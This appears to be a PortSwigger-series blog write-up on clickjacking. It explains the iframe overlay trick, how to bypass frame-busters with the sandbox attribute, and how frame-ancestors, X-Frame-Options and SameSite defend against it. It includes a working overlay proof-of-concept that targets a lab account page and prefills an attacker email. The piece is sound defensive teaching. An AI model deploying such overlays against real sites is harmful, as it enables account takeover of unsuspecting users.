---
title: "PortSwigger — Clickjacking (UI Redressing): `frame-ancestors` & SameSite"
description: "Blocking invisible iframe overlays with CSP `frame-ancestors` and `X-Frame-Options` instead of bypassable JavaScript frame-busters."
pubDate: "2024-09-21"
slug: "portswigger-clickjacking-frame-ancestors-defense"
category: "Web"
series: "portswigger"
seriesOrder: 13
difficulty: "Beginner"
tags: ["portswigger","web","http","csrf","xss"]
officialUrl: "https://portswigger.net/web-security"
featured: false
comments: true
readingTime: 5
---

Suppose you add a cryptographic anti-CSRF token to your account-deletion form and verify it strictly on the server. A cross-origin `<form>` submission from `evil.test` now fails with `403 Forbidden`—yet an attacker can still get your authenticated users to delete their own accounts in two clicks without ever reading or forging that CSRF token.

That is the core trick behind **Clickjacking (UI Redressing)**. Instead of forging a background HTTP request, the attacker loads your real page inside an invisible `<iframe>`, lines up a decoy button directly underneath your "Delete Account" button, and lets the victim's own mouse click submit the legitimate form—CSRF token, cookies, and all.

![Suisei Intro](/assets/images/manpage/suipad.gif)

---

## How the Compositor Trick Works

When a victim visits `https://attacker.example` and clicks a tempting decoy button, the browser routes the pointer event to whichever topmost hit-testable layer sits at those `(x, y)` coordinates. If an `<iframe>` pointing to `https://app.example/account` is stacked above the decoy with `opacity: 0.0001` (visually invisible, unlike `display: none` or `pointer-events: none` which disable hit testing), the click lands directly inside the framed origin:

```text
Victim Mouse Click at (x=120, y=310)
   │
   ▼
┌──────────────────────────────────────────────────────────┐
│ Layer 2 (z-index: 2, opacity: 0.0001)                    │
│ <iframe src="https://app.example/my-account?email=...">  │ ◄── Receives real click!
│   • Renders genuine app DOM + valid anti-CSRF token      │     Submits authenticated POST
└──────────────────────────────────────────────────────────┘
┌──────────────────────────────────────────────────────────┐
│ Layer 1 (z-index: 1)                                     │
│ <button>Claim Free Wallpaper</button>                    │ ◄── What the victim sees
└──────────────────────────────────────────────────────────┘
```

Because the form submission originates from inside the framed page's own window, anti-CSRF synchronizer tokens do nothing to stop it. The only thing stopping cookies from riding along is either a framing policy that refuses to load the document at all, or a `SameSite` cookie attribute that strips the session cookie on cross-site subframes.

---

## Inspecting Headers & Building a Minimal PoC

Start any framing check by inspecting the raw HTTP response headers on sensitive authenticated routes—account settings, OAuth consent dialogs, API key generators, and admin panels:

```bash
$ curl -sI https://lab.example.test/my-account | grep -iE '^(http/|x-frame-options|content-security-policy|set-cookie)'
HTTP/2 200
set-cookie: session=9f8e7d6c; Path=/; HttpOnly; Secure
```

Notice two gaps immediately: there is neither an `X-Frame-Options` header nor a `Content-Security-Policy` directive with `frame-ancestors`, and the `session` cookie omits `SameSite`. If the page also reflects a query parameter into an input field (for instance, pre-filling `?email=audit@attacker.example`), a single transparent overlay turns one click into an account takeover:

```html
<!doctype html>
<html lang="en">
<head>
  <style>
    .stage { position: relative; width: 600px; height: 420px; }
    iframe {
      position: relative;
      width: 600px; height: 420px;
      opacity: 0.0001; /* Visually hidden, still receives pointer events */
      z-index: 2;
    }
    .decoy {
      position: absolute;
      top: 295px; left: 52px;
      z-index: 1;
      padding: 10px 18px;
    }
  </style>
</head>
<body>
  <div class="stage">
    <button class="decoy">Claim Free Wallpaper</button>
    <iframe src="https://lab.example.test/my-account?email=audit@attacker.example"></iframe>
  </div>
</body>
</html>
```

In PortSwigger's multi-step clickjacking labs, the same layout simply places two sequential decoy targets ("Click Step 1", then "Click Step 2") aligned over an action button and its confirmation modal, or combines the overlay with an existing DOM-XSS sink triggered on click.

---

## Why Frame-Buster Scripts and `ALLOW-FROM` Fail

Before declarative CSP headers became universal, applications tried to break out of unauthorized frames using client-side JavaScript:

```javascript
// Legacy frame-buster — trivially neutralized by <iframe sandbox>
if (window.top !== window.self) {
  window.top.location = window.self.location;
}
```

Any attacker can neuter that check in one attribute using HTML5 `<iframe sandbox>`:

```html
<iframe
  sandbox="allow-forms allow-scripts allow-same-origin"
  src="https://lab.example.test/my-account">
</iframe>
```

Omitting `allow-top-navigation` from `sandbox` causes the browser to block `window.top.location = ...` with a security error while still letting scripts and form submissions inside the framed page run normally. Meanwhile, the legacy `X-Frame-Options: ALLOW-FROM https://partner.example` directive was never standardized consistently across engines and is ignored outright by modern Chromium and WebKit browsers.

---

## Declarative Defenses: `frame-ancestors`, `X-Frame-Options`, and `SameSite`

Durable protection happens before the browser ever paints pixels into a frame, using HTTP response headers and cookie attributes together:

```nginx
# Nginx reverse-proxy baseline for authenticated web routes
add_header Content-Security-Policy "frame-ancestors 'none';" always;
add_header X-Frame-Options "DENY" always;
```

Three engineering details make the difference between a checkbox header and an airtight policy:

1. **Prefer CSP `frame-ancestors` over `X-Frame-Options` alone:** Use `'none'` for pages that should never be embedded, `'self'` when only your own origin frames them (for internal modals or previews), or an explicit allowlist (`frame-ancestors 'self' https://portal.partner.example`). Unlike `X-Frame-Options: SAMEORIGIN`, which historically caused double-framing bypasses when an allowed origin wrapped a malicious outer frame, `frame-ancestors` validates **every** ancestor frame up to the top-level window.
2. **Mind Nginx's `always` flag and legacy conflicts:** Without `always`, Nginx drops `add_header` on `4xx`, `5xx`, and `302` redirect responses—leaving error pages or login redirects frameable. Conversely, if a widget route *intentionally* allows `https://partner.example` via `frame-ancestors`, omit `X-Frame-Options: DENY` / `SAMEORIGIN` on that route so older user agents do not conflict and break the integration.
3. **Set `SameSite=Lax` or `SameSite=Strict` on session cookies:** In modern browsers, both `Strict` and `Lax` withhold cookies on cross-site `<iframe>` loads (including `GET` iframes, because an iframe is not a top-level navigation). Note that older browsers without `SameSite` support ignore it, so cookies backstop `frame-ancestors` rather than replacing it.

For legitimate embeddable widgets that *must* run inside third-party frames (like payment confirmation or OAuth buttons), combine `frame-ancestors` allowlists with re-authentication popups or browser `IntersectionObserver` v2 (`trackVisibility: true`) checks before enabling sensitive buttons, ensuring the frame is genuinely visible and unoccluded.

---

## Quick Route Audit & Production Hardening

Run a small verification sweep across your main app routes, redirects, and error pages after any reverse-proxy change:

```python
import requests

ROUTES = ["/", "/login", "/my-account", "/oauth/authorize", "/nonexistent-404"]
BASE = "https://staging.example.test"

for path in ROUTES:
    r = requests.get(f"{BASE}{path}", allow_redirects=False, timeout=5)
    csp = r.headers.get("Content-Security-Policy", "")
    xfo = r.headers.get("X-Frame-Options", "")
    assert "frame-ancestors" in csp.lower(), f"{path} ({r.status_code}) missing CSP frame-ancestors"
    assert xfo.upper() in {"DENY", "SAMEORIGIN"}, f"{path} ({r.status_code}) weak XFO: {xfo!r}"
print("All routes enforce framing protections.")
```

- **Enforce `Content-Security-Policy: frame-ancestors 'none'` (or `'self'`)** across all HTML, redirect, and error responses (`add_header ... always`).
- **Keep `X-Frame-Options: DENY` / `SAMEORIGIN`** for legacy client coverage unless an explicit third-party `frame-ancestors` embed is required.
- **Mark session cookies `HttpOnly; Secure; SameSite=Lax`** (or `Strict` for admin consoles) so cross-site iframes load unauthenticated even if a header is misconfigured on a single route.
- **Require step-up confirmation or password re-entry** on irreversible actions like MFA removal, email changes, or account deletion.

Until next time — **Otsumachi!!** 💙☄️✨

![Otsumachi](/assets/images/linux/suimaid.gif)
